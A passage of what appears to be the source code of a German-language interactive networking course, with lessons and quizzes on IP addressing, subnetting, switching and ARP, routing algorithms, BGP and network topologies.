<p>Jede Adresse teilt sich in ein <strong>Netzpräfix</strong> (in welchem Netz du bist) und einen <strong>Hostanteil</strong> (welches Gerät in diesem Netz). Die Grenze schreibt man in <strong>CIDR</strong>-Notation: <code>192.168.1.42/24</code> heißt „die ersten 24 Bit sind das Netz“. Geräte mit demselben Präfix sind im selben lokalen Netz und reden direkt miteinander; alles andere geht ans <strong>Default-Gateway</strong> (deinen Router).</p>
${n("Eine IP ist wie eine Postanschrift. Das Präfix ist die Straße („Hauptstraße“), der Hostanteil die Hausnummer. Der Briefträger (Router) braucht nur die Straße, um in die Nähe zu kommen; die letzten Meter erledigt die Nummer.")}

<h2 id="special">Besondere Bereiche, die man kennen sollte</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Bereich</th><th>Bedeutung</th></tr>
<tr><td><code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code></td><td>Privat (RFC 1918) – wird im öffentlichen Internet nicht geroutet; hinter NAT genutzt</td></tr>
<tr><td><code>127.0.0.0/8</code></td><td>Loopback – <code>127.0.0.1</code> ist „dieser Rechner“</td></tr>
<tr><td><code>169.254.0.0/16</code></td><td>Link-Local – selbst vergeben, wenn DHCP scheitert</td></tr>
<tr><td><code>100.64.0.0/10</code></td><td>Carrier-Grade-NAT (Provider)</td></tr>
<tr><td><code>224.0.0.0/4</code></td><td>Multicast</td></tr>
<tr><td><code>255.255.255.255</code></td><td>Eingeschränkter Broadcast</td></tr>
</table></div>

<h2 id="dhcp">Wie man eine Adresse bekommt: DHCP</h2>
<p>Wenn dein Laptop ins WLAN kommt, hat er noch keine IP. Er sendet eine <strong>DHCP</strong>-Anfrage als Broadcast, und ein Server (meist dein Router) verleiht ihm eine Adresse, Subnetzmaske, Default-Gateway und DNS-Server. Die vier Nachrichten ergeben <strong>DORA</strong>: <em>Discover → Offer → Request → Acknowledge</em>.</p>

${e("IPv6: 128 Bit und (theoretisch) kein NAT mehr",`
<p>IPv4 hat nur ~4,3 Milliarden Adressen – je nach Region seit 2011–2019 erschöpft. <strong>IPv6</strong> nutzt 128-Bit-Adressen, geschrieben als acht 16-Bit-Gruppen in Hex:</p>
<pre class="code">2001:0db8:0000:0000:0000:ff00:0042:8329
<span class="c"># führende Nullen weg, eine Nullfolge mit :: abkürzen</span>
2001:db8::ff00:42:8329</pre>
<ul>
<li>Das übliche LAN-Präfix ist ein <strong>/64</strong> – 18 Trillionen Adressen pro Subnetz.</li>
<li>Hosts können sich per <strong>SLAAC</strong> (zustandslose Autokonfiguration) aus Router Advertisements selbst konfigurieren.</li>
<li>ARP wird durch <strong>Neighbor Discovery</strong> (ICMPv6) ersetzt. Broadcast gibt es nicht – nur Multicast.</li>
<li><code>::1</code> ist Loopback; <code>fe80::/10</code> ist Link-Local; <code>2000::/3</code> ist Global Unicast.</li>
</ul>
<p>Die meisten Netze laufen heute im <strong>Dual Stack</strong> – IPv4 und IPv6 gleichzeitig – und Clients bevorzugen IPv6, wobei „Happy Eyeballs“ beide gegeneinander antreten lässt. Mehr in der Lektion <a href="#/learn/ipv6">IPv6 im Detail</a>.</p>`)}
${e("Klassen-Geschichte: warum man noch „Klasse C“ hört",`
<p>Vor 1993 bestimmten die ersten Bits die Netzgröße: Klasse A (<code>0xxx</code>, /8), Klasse B (<code>10xx</code>, /16), Klasse C (<code>110x</code>, /24). Das verschwendete riesige Blöcke – eine Organisation mit 300 Hosts bekam eine Klasse B mit 65 534. <strong>CIDR</strong> (Classless Inter-Domain Routing) erlaubte Präfixe beliebiger Länge und die <em>Zusammenfassung</em> von Routen, was die Internet-Routingtabelle vor der Explosion bewahrte. „Klasse C“ ist heute nur Umgangssprache für ein /24.</p>`)}
`,checks:[{after:"what-ip",q:"Wie viele Bits hat eine IPv4-Adresse?",a:["8","32","128"],c:1,why:"Vier Oktette zu je 8 Bit: 32 Bit. (128 ist IPv6.)"},{after:"net-host",q:"Wie viele Bits sind bei 192.168.1.42/24 der Netzanteil?",a:["24","8","42"],c:0,why:"/24 bedeutet: Die ersten 24 Bit benennen das Netz, die letzten 8 den Host."},{after:"special",q:"Was ist 127.0.0.1?",a:["Dein Router","Der eigene Rechner (Loopback)","Ein öffentlicher DNS-Server"],c:1,why:"Der Loopback-Bereich 127.0.0.0/8 bedeutet immer „dieser Rechner“."},{after:"dhcp",q:"Was verteilt DHCP außer einer IP-Adresse?",a:["Subnetzmaske, Gateway und DNS-Server","Die MAC-Adresse","Das WLAN-Passwort"],c:0,why:"Die Zuteilung enthält alles, was man braucht, um online zu gehen."}],quiz:[{q:"Was ist 11000000 in Dezimal?",a:["128","192","224","240"],c:1,why:"128 + 64 = 192."},{q:"Welche Adresse ist privat?",a:["8.8.8.8","172.20.1.5","172.40.1.5","193.168.0.1"],c:1,why:"172.16.0.0/12 umfasst 172.16.x.x – 172.31.x.x; 172.20.1.5 liegt darin."},{q:"Wofür steht DORA bei DHCP?",a:["Detect, Open, Route, Accept","Discover, Offer, Request, Acknowledge","Deliver, Organize, Reply, Assign","Domain, Origin, Resolve, Answer"],c:1,why:"Die vier DHCP-Nachrichten: Discover, Offer, Request, Acknowledge."}]},{id:"subnetting",level:"core",icon:"🧮",color:"#ff7a45",minutes:12,title:"Subnetting",summary:"Masken, Netz- und Broadcastadressen und Netze in Stücke teilen.",body:`
<h2 id="masks">Subnetzmasken</h2>
<p>Die Präfixlänge lässt sich auch als <strong>Subnetzmaske</strong> schreiben: 1en für Netzbits, 0en für Hostbits. <code>/24</code> = <code>11111111.11111111.11111111.00000000</code> = <code>255.255.255.0</code>. Ein bitweises UND zwischen IP und Maske ergibt die <strong>Netzadresse</strong>.</p>
<pre class="code">  192.168.  1. 42   11000000.10101000.00000001.<span class="s">00101010</span>
& 255.255.255.  0   11111111.11111111.11111111.<span class="c">00000000</span>
= 192.168.  1.  0   <span class="k">Netzadresse</span></pre>

<h2 id="calc">Der Subnetzrechner</h2>
<p>Gib eine beliebige Adresse und ein Präfix ein. Sieh die Netzbits (violett) und Hostbits (mint) und wie sich der Adressbereich beim Verschieben des Präfixes ändert.</p>
<div data-widget="subnet"></div>

<h2 id="rules">Faustregeln</h2>
<ul>
<li>Ein /<em>n</em> hat 2<sup>(32−n)</sup> Adressen. Zieh 2 für nutzbare Hosts ab – die erste ist die <strong>Netzadresse</strong>, die letzte die <strong>Broadcastadresse</strong>.</li>
<li>Jedes zusätzliche Präfixbit halbiert die Größe: /24 = 256, /25 = 128, /26 = 64, /27 = 32, /28 = 16, /29 = 8, /30 = 4.</li>
<li>Subnetzgrenzen sind Vielfache der Blockgröße. In einem /26 (Block 64) beginnen die Netze bei .0, .64, .128, .192.</li>
<li><code>/31</code> ist auf Punkt-zu-Punkt-Leitungen erlaubt (2 Hosts, kein Broadcast); <code>/32</code> ist eine Einzelhost-Route.</li>
</ul>
${n("Subnetting ist Pizza schneiden. Das /24 ist die ganze Pizza mit 256 Stücken Adressraum; jedes zusätzliche Präfixbit halbiert jedes Stück.")}

<h2 id="why-subnet">Warum überhaupt subnetten?</h2>
<p>Kleinere Broadcast-Domänen bedeuten weniger Rauschen; getrennte Subnetze für Gäste, Kameras und Server erlauben Firewalls dazwischen; und gute Adresspläne lassen Router viele Subnetze zu einer Route <strong>zusammenfassen</strong>.</p>
<h2 id="practice">Üben</h2>
<p>Bereit? Finde Netzadresse, Broadcast und Hostanzahl. Jede richtige Antwort bringt XP. Für die räumliche Version spiel <a href="#/play/blocks">Subnetz-Blöcke</a>.</p>
<div data-widget="subnet-practice"></div>

${e("VLSM: Subnetting mit variabler Länge Schritt für Schritt",`
<p>Gegeben <code>10.0.0.0/24</code>: Teile Subnetze für 100, 50, 20 und 2 Hosts auf. Immer das <strong>größte zuerst</strong>, damit Blöcke ausgerichtet bleiben:</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Bedarf</th><th>Block</th><th>Präfix</th><th>Subnetz</th><th>Nutzbarer Bereich</th></tr>
<tr><td>100</td><td>128</td><td>/25</td><td>10.0.0.0/25</td><td>.1 – .126</td></tr>
<tr><td>50</td><td>64</td><td>/26</td><td>10.0.0.128/26</td><td>.129 – .190</td></tr>
<tr><td>20</td><td>32</td><td>/27</td><td>10.0.0.192/27</td><td>.193 – .222</td></tr>
<tr><td>2</td><td>4</td><td>/30</td><td>10.0.0.224/30</td><td>.225 – .226</td></tr>
</table></div>
<p>Damit bleiben <code>10.0.0.228/30</code> bis <code>10.0.0.255</code> frei für Wachstum.</p>`)}
${e("Routenzusammenfassung (Supernetting)",`
<p>Ein Router, der <code>192.168.0.0/24</code>, <code>.1.0/24</code>, <code>.2.0/24</code> und <code>.3.0/24</code> ankündigt, kann stattdessen eine Route ankündigen: <code>192.168.0.0/22</code>. Schreib die Adressen binär untereinander und behalte die gemeinsamen Bits:</p>
<pre class="code">192.168.000000<span class="s">00</span>.0
192.168.000000<span class="s">01</span>.0
192.168.000000<span class="s">10</span>.0
192.168.000000<span class="s">11</span>.0
         ^^^^^^ 22 gemeinsame Bits →  <span class="k">192.168.0.0/22</span></pre>
<p>Die globale BGP-Tabelle hat über 1 Million IPv4-Routen; Zusammenfassung verhindert, dass sie noch viel größer ist.</p>`)}
`,checks:[{after:"masks",q:"Welche Subnetzmaske ist /24?",a:["255.255.0.0","255.255.255.0","255.255.255.255"],c:1,why:"24 Einsen = drei volle Oktette mit 255, dann 0."},{after:"rules",q:"Wo können /26-Subnetze beginnen?",a:[".0, .64, .128, .192",".0, .26, .52, .78","Überall"],c:0,why:"Ein /26 hat 64 Adressen, also beginnen Subnetze bei Vielfachen von 64."},{after:"why-subnet",q:"Was ist ein guter Grund für Subnetze?",a:["Gäste, Kameras und Server trennen, mit Firewall dazwischen","Mehr öffentliche IP-Adressen bekommen","WLAN schneller machen"],c:0,why:"Getrennte Subnetze bedeuten kleinere Broadcast-Bereiche und Stellen, an denen man filtern kann."}],quiz:[{q:"Wie viele nutzbare Hosts hat ein /27?",a:["32","30","62","14"],c:1,why:"2^(32−27) = 32 Adressen, minus Netz und Broadcast = 30."},{q:"Wie lautet die Netzadresse von 10.1.1.77/26?",a:["10.1.1.0","10.1.1.64","10.1.1.76","10.1.1.128"],c:1,why:"/26-Blöcke sind 64 breit: .0, .64, .128, .192. 77 liegt in .64–.127."},{q:"Welche Maske entspricht /20?",a:["255.255.240.0","255.255.255.240","255.255.224.0","255.240.0.0"],c:0,why:"20 Bit = 8 + 8 + 4, und 11110000 = 240 im dritten Oktett."}]},{id:"switching",level:"core",icon:"🔀",color:"#ff5c9a",minutes:10,title:"Ethernet, Switches & ARP",summary:"MAC-Adressen, wie Switches lernen und wie IPs auf MACs abgebildet werden.",body:`
<h2 id="mac">MAC-Adressen</h2>
<p>Jede Netzwerkschnittstelle hat eine 48-Bit-<strong>MAC-Adresse</strong>, geschrieben wie <code>3c:22:fb:9a:10:4e</code>. Die ersten 24 Bit kennzeichnen den Hersteller (die OUI). MACs zählen nur auf der <strong>lokalen Leitung</strong> – sie verlassen dein LAN nie.</p>

<h2 id="switch">Wie ein Switch lernt</h2>
<p>Ein <strong>Switch</strong> leitet Ethernet-Rahmen zwischen Ports weiter. Anfangs weiß er nichts. Jedes Mal, wenn ein Rahmen ankommt, notiert er „<em>Quell-MAC X hängt an Port P</em>“ in seiner <strong>MAC-Adresstabelle</strong>. Zum Weiterleiten:</p>
<ol>
<li>Steht die Ziel-MAC in der Tabelle → nur an diesen einen Port senden (<strong>weiterleiten</strong>).</li>
<li>Ist sie unbekannt → an jeden Port außer dem Eingangsport senden (<strong>fluten</strong>).</li>
<li>Ist das Ziel der Broadcast <code>ff:ff:ff:ff:ff:ff</code> → fluten.</li>
</ol>
<p>Wähle unten Sender und Empfänger und sieh zu, wie sich die Tabelle füllt.</p>
<div data-widget="switch"></div>
${n("Ein Switch ist ein Empfangsmitarbeiter in einem neuen Büro. Beim ersten Brief für „Alice“ ruft er ihn in jeden Flur. Aber er merkt sich, aus welchem Flur Alices eigene Briefe kommen – und geht beim nächsten Mal direkt dorthin.")}

<h2 id="arp">ARP: von IP zu MAC</h2>
<p>Dein Laptop kennt die <em>IP</em>, die er erreichen will, aber Ethernet braucht eine <em>MAC</em>. <strong>ARP</strong> (Address Resolution Protocol) löst das: Es sendet als Broadcast „<em>Wer hat 192.168.1.20? Sag es 192.168.1.10</em>“. Der Besitzer antwortet direkt mit seiner MAC, und beide Seiten speichern die Antwort in einer <strong>ARP-Tabelle</strong>. Deine siehst du mit <code>arp -a</code>.</p>
${t("Liegt das Ziel <em>außerhalb</em> deines Subnetzes, fragst du per ARP nach der MAC des <strong>Default-Gateways</strong>, nicht des Zielservers. Der Rahmen geht an den Router; das IP-Paket darin ist weiterhin an den Server adressiert.")}

<h2 id="hub-switch-router">Hub vs. Switch vs. Router</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Gerät</th><th>Schicht</th><th>Entscheidet anhand</th><th>Verhalten</th></tr>
<tr><td>Hub</td><td>1</td><td>Nichts</td><td>Wiederholt jedes Bit an jeden Port (eine Kollisionsdomäne)</td></tr>
<tr><td>Switch</td><td>2</td><td>MAC-Tabelle</td><td>Leitet Rahmen an den richtigen Port; flutet Broadcasts</td></tr>
<tr><td>Router</td><td>3</td><td>Routingtabelle</td><td>Verbindet verschiedene IP-Netze; blockt Broadcasts</td></tr>
</table></div>

${e("VLANs: viele LANs auf einem Switch",`
<p>Ein <strong>VLAN</strong> teilt einen physischen Switch in mehrere logische – Gäste in VLAN 20 sehen Server in VLAN 10 auf Schicht 2 nicht. Zwischen Switches trägt ein <strong>Trunk</strong> viele VLANs, indem jeder Rahmen ein 4-Byte-<strong>802.1Q-Tag</strong> mit 12-Bit-VLAN-ID (1–4094) bekommt. Um von einem VLAN ins andere zu kommen, braucht man einen Router (oder Layer-3-Switch) – genau dort setzt man Firewall-Regeln. Mehr in der Lektion <a href="#/learn/vlans">VLANs & Spanning Tree</a>.</p>`)}
${e("Schleifen, Broadcast-Stürme und Spanning Tree",`
<p>Redundante Verbindungen zwischen Switches erzeugen <strong>Schleifen</strong>. Ethernet-Rahmen haben keine TTL, also würde ein einziger Broadcast ewig kreisen und sich vervielfachen, bis das Netz zusammenbricht (ein <em>Broadcast-Sturm</em>). <strong>STP</strong> (Spanning Tree Protocol, 802.1D) wählt eine <em>Root-Bridge</em> und blockiert gerade so viele Ports, dass die Topologie ein schleifenfreier Baum wird; fällt eine Leitung aus, wird ein blockierter Port freigegeben. Rapid STP (802.1w) konvergiert in etwa einer Sekunde statt 30–50. Moderne Rechenzentren vermeiden STP ganz mit gerouteten Layer-3-Fabrics.</p>`)}
${e("ARP-Spoofing – warum das LAN nicht automatisch vertrauenswürdig ist",`
<p>ARP hat keine Authentifizierung: Jeder kann „<em>192.168.1.1 ist bei aa:bb:cc…</em>“ senden. Ein Angreifer kann Caches vergiften und sich in den Verkehr hängen. Abwehr: <strong>Dynamic ARP Inspection</strong> auf Switches (prüft ARP gegen DHCP-Leases), Port Security – und vor allem Ende-zu-Ende-Verschlüsselung (TLS), sodass ein Mann in der Mitte nur Chiffretext sieht.</p>`)}
`,checks:[{after:"mac",q:"Wie weit reist eine MAC-Adresse?",a:["Durchs ganze Internet","Nur im lokalen Netz","Nur im Laptop"],c:1,why:"Router ersetzen den Rahmen bei jedem Hop; MACs verlassen das LAN nie."},{after:"switch",q:"Wie lernt ein Switch, wo ein Gerät steckt?",a:["Aus der Absender-MAC empfangener Rahmen","Aus DNS","Der Admin trägt es ein"],c:0,why:"Jeder ankommende Rahmen verrät: „Diese MAC wohnt hinter diesem Port.“"},{after:"arp",q:"Du sendest an einen Server außerhalb deines Subnetzes. Wessen MAC fragst du per ARP an?",a:["Die des Servers","Die des DNS-Servers","Die des Standard-Gateways"],c:2,why:"Der Rahmen geht nur bis zum nächsten Hop, deinem Router; das IP-Paket darin nennt weiterhin den Server."},{after:"hub-switch-router",q:"Welches Gerät verbindet verschiedene IP-Netze und stoppt Broadcasts?",a:["Hub","Switch","Router"],c:2,why:"Router arbeiten auf Schicht 3 und leiten keine Broadcasts weiter."}],quiz:[{q:"Was macht ein Switch mit einem Rahmen für eine unbekannte Ziel-MAC?",a:["Verwirft ihn","Flutet ihn an alle anderen Ports","Schickt ihn an den Router","Fragt DNS"],c:1,why:"Unbekannter Unicast wird geflutet; die Antwort lehrt den Switch dann, wo diese MAC hängt."},{q:"Was bildet ARP ab?",a:["Hostnamen auf IPs","IPs auf MAC-Adressen","Ports auf Prozesse","MACs auf VLANs"],c:1,why:"ARP löst eine IPv4-Adresse des nächsten Hops in die MAC auf, die für den Ethernet-Rahmen nötig ist."},{q:"Dein PC (192.168.1.10/24) sendet an 8.8.8.8. Wessen MAC steht im Rahmen?",a:["Die von 8.8.8.8","Die des Default-Gateways","Die Broadcast-MAC","Deine eigene"],c:1,why:"8.8.8.8 liegt außerhalb des Subnetzes, also ist der Rahmen an den Router (Default-Gateway) adressiert."}]},{id:"routing",level:"core",icon:"🧭",color:"#5cf2c2",minutes:12,title:"Routing",summary:"Routingtabellen, Longest-Prefix-Match, kürzeste Wege und BGP.",body:`
<h2 id="routers">Was ein Router tut</h2>
<p>Ein <strong>Router</strong> verbindet Netze. Für jedes Paket liest er die Ziel-IP, schlägt sie in seiner <strong>Routingtabelle</strong> nach, verringert die TTL und schickt das Paket über das gewählte Interface zum <strong>nächsten Hop</strong>. Das wiederholt er Millionen Mal pro Sekunde.</p>
<h3>Longest-Prefix-Match</h3>
<p>Mehrere Routen können zu einem Ziel passen. Der Router wählt die <strong>spezifischste</strong> – das längste Präfix. Die <code>0.0.0.0/0</code>-<strong>Default-Route</strong> passt auf alles und ist daher der letzte Ausweg.</p>
<div data-widget="lpm"></div>

<h2 id="dynamic">Tabellen automatisch bauen</h2>
<p>Kleine Netze nutzen <strong>statische Routen</strong>, die ein Admin eintippt. Größere nutzen <strong>Routingprotokolle</strong>, damit Router Wege lernen und auf Ausfälle reagieren:</p>
<ul>
<li><strong>Distanzvektor</strong> (RIP): Router sagen Nachbarn „ich erreiche X in N Hops“. Einfach, aber langsam beim Konvergieren.</li>
<li><strong>Link-State</strong> (OSPF, IS-IS): Jeder Router flutet eine Karte seiner Verbindungen, dann rechnet jeder mit dem <strong>Dijkstra</strong>-Algorithmus auf der ganzen Karte.</li>
<li><strong>Pfadvektor</strong> (BGP): zwischen Organisationen im Internet; wählt Routen nach Richtlinien, nicht nur nach Entfernung.</li>
</ul>
<p>Unten ist ein Link-State-Netz. Ändere Kosten, kappe Leitungen und sieh, wie Dijkstra den Baum kürzester Wege neu berechnet.</p>
<div data-widget="dijkstra"></div>
${n("Distanzvektor ist, Fremde nach dem Weg zu fragen („der Bahnhof ist 3 Straßen in diese Richtung“). Link-State ist: Jeder teilt seinen Stadtplan, und du planst die Route selbst.")}

<h2 id="traceroute">Routen sehen: traceroute</h2>
<p><code>traceroute</code> (bzw. <code>tracert</code> unter Windows) sendet Pakete mit TTL = 1, 2, 3 … Jeder Router, der die TTL auf 0 senkt, schickt eine ICMP-Nachricht „Time Exceeded“ zurück – und verrät sich damit. So kartiert man den Weg zu einem Server Hop für Hop.</p>
<pre class="code"><span class="k">$</span> traceroute example.com
 1  192.168.1.1      1.2 ms   <span class="c"># dein Heimrouter</span>
 2  10.42.0.1        8.9 ms   <span class="c"># Zugangsnetz des Providers</span>
 3  core1.par.isp    9.5 ms
 4  ix.paris.net    10.1 ms   <span class="c"># Internet-Knoten</span>
 5  93.184.215.14   18.7 ms   <span class="c"># Ziel</span></pre>
<p>Willst du selbst das Paket <em>sein</em>? Spiel <a href="#/play/runner">Packet Runner 3D</a>.</p>

${e("BGP: das Routingprotokoll, das das Internet zusammenhält",`
<p>Jede Organisation mit eigenem Netz ist ein <strong>autonomes System</strong> mit Nummer (AS15169 ist Google, AS13335 Cloudflare). BGP-Router tauschen <em>Präfixe</em> zusammen mit dem <strong>AS-Pfad</strong> aus – der Liste der Netze, durch die die Route lief. Der Pfad verhindert Schleifen (verwirf jede Route mit deinem eigenen AS) und steuert Richtlinien.</p>
<p>Die Routenwahl folgt Geschäftsbeziehungen: Routen von <em>Kunden</em> bevorzugen (die zahlen dir), dann von <em>Peers</em> (kostenloser Austausch), dann von <em>Providern</em> (denen du zahlst). Erst danach kommen Kriterien wie der kürzeste AS-Pfad.</p>
<p>Weil BGP Nachbarn vertraut, verbreiten sich Fehler: Ein <strong>Route Leak</strong> oder <strong>Hijack</strong> kann große Teile des Internets ins Leere laufen lassen. <strong>RPKI</strong> lässt Netze kryptografisch signieren, welches AS welches Präfix ankündigen darf, und Router verwerfen ungültige Ankündigungen zunehmend.</p>`)}
${e("Dijkstra in Code",`
<pre class="code"><span class="k">function</span> dijkstra(graph, src) {
  <span class="k">const</span> dist = {}, prev = {}, todo = <span class="k">new</span> Set(Object.keys(graph));
  <span class="k">for</span> (<span class="k">const</span> v <span class="k">of</span> todo) dist[v] = Infinity;
  dist[src] = <span class="n">0</span>;
  <span class="k">while</span> (todo.size) {
    <span class="c">// den nächstgelegenen unbesuchten Knoten nehmen</span>
    <span class="k">const</span> u = [...todo].reduce((a, b) => dist[a] &lt; dist[b] ? a : b);
    todo.delete(u);
    <span class="k">for</span> (<span class="k">const</span> [v, cost] <span class="k">of</span> Object.entries(graph[u])) {
      <span class="k">if</span> (dist[u] + cost &lt; dist[v]) { dist[v] = dist[u] + cost; prev[v] = u; }
    }
  }
  <span class="k">return</span> { dist, prev };
}</pre>
<p>Echte Router nutzen eine Prioritätswarteschlange (O((V+E) log V)) und inkrementelles SPF, damit eine einzelne Leitungsänderung nicht alles neu berechnet.</p>`)}
${e("ECMP, Anycast und wie große Seiten Last verteilen",`
<p>Sind zwei Wege gleich teuer, nutzen Router <strong>ECMP</strong> (Equal-Cost Multipath) und hashen das 5-Tupel jedes Flows, damit die Pakete einer Verbindung auf einem Weg bleiben (keine Umsortierung). <strong>Anycast</strong> kündigt <em>dasselbe</em> IP-Präfix von vielen Orten an; BGP liefert dich dann automatisch beim nächsten ab – so antworten <code>1.1.1.1</code> und Root-DNS-Server mit einer Adresse aus Hunderten Städten.</p>`)}
`,checks:[{after:"routers",q:"Wann nutzt ein Router die Route 0.0.0.0/0?",a:["Für jedes Paket zuerst","Nur für lokalen Verkehr","Wenn keine genauere Route passt"],c:2,why:"Die Standardroute passt auf alles und ist deshalb der letzte Ausweg."},{after:"dynamic",q:"Bei welcher Protokollart kennt jeder Router die ganze Karte?",a:["Distanzvektor (RIP)","Link-State (OSPF)","Statische Routen"],c:1,why:"Link-State-Router verteilen ihre Verbindungen, dann rechnet jeder Dijkstra auf der ganzen Karte."},{after:"traceroute",q:"Welche Nachricht verrät traceroute jeden Router?",a:["ICMP „Time Exceeded“","Eine DNS-Antwort","Ein TCP-SYN"],c:0,why:"Wenn die TTL 0 erreicht, meldet sich der Router und zeigt so seine Adresse."}],quiz:[{q:"Es gibt die Routen 10.0.0.0/8, 10.1.0.0/16 und 10.1.2.0/24. Wohin geht 10.1.2.9?",a:["10.0.0.0/8","10.1.0.0/16","10.1.2.0/24","Die Default-Route"],c:2,why:"Longest-Prefix-Match: /24 ist die spezifischste passende Route."},{q:"Welchen Algorithmus nutzt OSPF zur Wegberechnung?",a:["Bellman-Ford","Dijkstra","Round Robin","Spanning Tree"],c:1,why:"Link-State-Protokolle wie OSPF und IS-IS nutzen Dijkstras Shortest-Path-First-Algorithmus."},{q:"Wie entdeckt traceroute jeden Hop?",a:["Es fragt DNS","Es erhöht die TTL und liest ICMP-„Time Exceeded“-Antworten","Es liest die Routingtabelle aus der Ferne","Es nutzt ARP"],c:1,why:"Jeder Router, der ein Paket mit abgelaufener TTL verwirft, antwortet mit ICMP Time Exceeded und verrät sich."}]},{id:"what-is-a-network",level:"foundations",icon:"🕸️",color:"#5cf2c2",minutes:8,title:"Was ist ein Netzwerk?",summary:"Knoten, Verbindungen, Topologien – und warum das Internet ein Netz aus Netzen ist.",body:`
<h2 id="nodes-links">Knoten und Verbindungen</h2>
<p>Ein <strong>Netzwerk</strong> ist einfach eine Menge von Geräten (<strong>Knoten</strong>), die über <strong>Verbindungen</strong> (Links) Daten austauschen können. Dein Handy, ein Laptop, eine smarte Glühbirne, ein Server im Rechenzentrum und der Router im Regal sind alles Knoten. Verbindungen können Kupferkabel, Glasfasern oder Funkwellen (WLAN, 5G) sein.</p>
${n("Stell dir ein Straßennetz vor. Häuser sind Knoten, Straßen sind Verbindungen, und Briefe und Pakete zwischen den Häusern sind die <em>Daten</em>. Netzwerktechnik ist alles, was dafür sorgt, dass jedes Paket an der richtigen Tür ankommt – auch wenn eine Straße gesperrt ist.")}
<p>Jedes Netzwerk, von zwei Laptops an einem Kabel bis zum weltweiten Internet, beantwortet dieselben Fragen:</p>
<ul>
  <li><strong>Adressierung</strong> – wie benenne ich das Ziel?</li>
  <li><strong>Weiterleitung</strong> – über welche Verbindung sollen diese Daten als Nächstes?</li>
  <li><strong>Teilen</strong> – wie teilen sich viele Gespräche dieselben Leitungen?</li>
  <li><strong>Zuverlässigkeit</strong> – was passiert, wenn etwas kaputtgeht oder Daten verloren gehen?</li>
</ul>

<h2 id="topologies">Topologien: die Form eines Netzes</h2>
<p>Eine <strong>Topologie</strong> beschreibt, wie Knoten verkabelt sind. Jede Form tauscht Kosten gegen Ausfallsicherheit. Probier sie unten aus: Wähle ein Layout und <em>klicke eine Verbindung an, um sie zu kappen</em>. Sieh, welche Knoten sich noch erreichen.</p>
<div data-widget="topology"></div>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Topologie</th><th>Vorteile</th><th>Nachteile</th><th>Wo man sie sieht</th></tr>
<tr><td>Bus</td><td>Billig, einfach</td><td>Ein Bruch teilt alles; Kollisionen</td><td>Frühes Ethernet (Koax)</td></tr>
<tr><td>Stern</td><td>Leicht zu verwalten; ein defektes Kabel trifft nur einen Knoten</td><td>Die Mitte ist ein einzelner Ausfallpunkt</td><td>Dein WLAN zu Hause, Büro-Switches</td></tr>
<tr><td>Ring</td><td>Vorhersagbar; übersteht einen Bruch, wenn bidirektional</td><td>Zwei Brüche teilen ihn</td><td>Glasfaserringe in Städten, Token Ring</td></tr>
<tr><td>Vermascht</td><td>Sehr ausfallsicher, viele Wege</td><td>Teuer: n(n−1)/2 Verbindungen bei Vollvermaschung</td><td>Internet-Backbone, Rechenzentren</td></tr>
</table></div>

<h2 id="lan-wan">LAN, WAN und das Internet</h2>
<p>Ein <strong>LAN</strong> (Local Area Network) umfasst eine Wohnung, ein Büro oder einen Campus – meist gehört es einer Organisation. Ein <strong>WAN</strong> (Wide Area Network) erstreckt sich über Städte oder Kontinente. Das <strong>Internet</strong> ist ein riesiges Netz <em>aus</em> Netzen: Zehntausende unabhängig betriebene Netze (sogenannte <strong>autonome Systeme</strong>), die vereinbaren, Verkehr auszutauschen.</p>
${t("Dein Heimnetz ist ein LAN. Dein Internetanbieter (ISP) verbindet dieses LAN mit seinem eigenen Netz, das mit anderen Anbietern, Cloud-Providern und Content-Netzen verbunden ist – und dieses Geflecht ist das Internet.")}

<h2 id="packets">Paketvermittlung</h2>
<p>Alte Telefonnetze nutzten <strong>Leitungsvermittlung</strong>: Ein Anruf reservierte für seine gesamte Dauer einen festen Weg. Das Internet nutzt <strong>Paketvermittlung</strong>: Daten werden in kleine Stücke, sogenannte <strong>Pakete</strong>, zerlegt, und jedes trägt seine eigene Zieladresse. Router leiten Pakete unabhängig voneinander weiter – so teilen sich viele Gespräche die Leitungen effizient, und Verkehr kann um Ausfälle herumfließen.</p>
${n("Leitungsvermittlung ist, einen ganzen Zug für einen Fahrgast zu buchen. Paketvermittlung ist: Alle teilen sich Busse, und jeder Fahrgast hat ein Ticket mit seinem Ziel.")}

${e("Netze messen: Bandbreite, Latenz, Jitter und Verlust",`
<p>Vier Zahlen beschreiben, wie sich ein Weg „anfühlt“:</p>
<ul>
<li><strong>Bandbreite / Durchsatz</strong> – wie viele Bits pro Sekunde fließen können (Mbit/s, Gbit/s). Bandbreite ist die Kapazität, Durchsatz das, was tatsächlich ankommt.</li>
<li><strong>Latenz</strong> – wie lange ein Bit bis zum Ziel braucht. Sie ist die Summe aus <em>Ausbreitung</em> (Entfernung ÷ Lichtgeschwindigkeit im Medium, ca. 200 000 km/s in Glasfaser), <em>Übertragung</em> (Paketgröße ÷ Leitungsrate), <em>Verarbeitung</em> und <em>Warteschlangen</em>.</li>
<li><strong>Jitter</strong> – Schwankung der Latenz. Schlecht für Sprache und Video.</li>
<li><strong>Paketverlust</strong> – der Anteil der Pakete, die nie ankommen, meist weil eine Warteschlange übergelaufen ist.</li>
</ul>
<p>Das <strong>Bandbreite-Verzögerungs-Produkt</strong> (Bandbreite × Rundlaufzeit) sagt, wie viele Bits gleichzeitig „unterwegs“ sind. Eine 1-Gbit/s-Leitung mit 80 ms RTT hält 10 MB in der Luft – deshalb braucht TCP auf langen, dicken Leitungen große Fenster.</p>
<pre class="code"><span class="c"># Ausbreitungsverzögerung Paris → New York (~5 800 km Glasfaser)</span>
5 800 km ÷ 200 000 km/s ≈ <span class="n">29 ms</span> einfach  →  mind. ~58 ms RTT</pre>
<p>Kein Geld der Welt schlägt die Physik: Die Lichtgeschwindigkeit setzt eine Untergrenze für die Latenz – deshalb stellen CDNs Server in deine Nähe.</p>
`)}
${e("Graphentheorie: warum vermaschte Netze überleben",`
<p>Ein Netz ist ein <strong>Graph</strong> G = (V, E). Ausfallsicherheit hängt am <em>Zusammenhang</em>: Der <strong>Kantenzusammenhang</strong> λ(G) ist die kleinste Zahl an Verbindungen, die man kappen muss, um den Graphen zu teilen. Ein Stern hat λ = 1 (eine Speiche kappen isoliert ein Blatt). Ein Ring hat λ = 2. Ein Vollmaschennetz aus n Knoten hat λ = n − 1.</p>
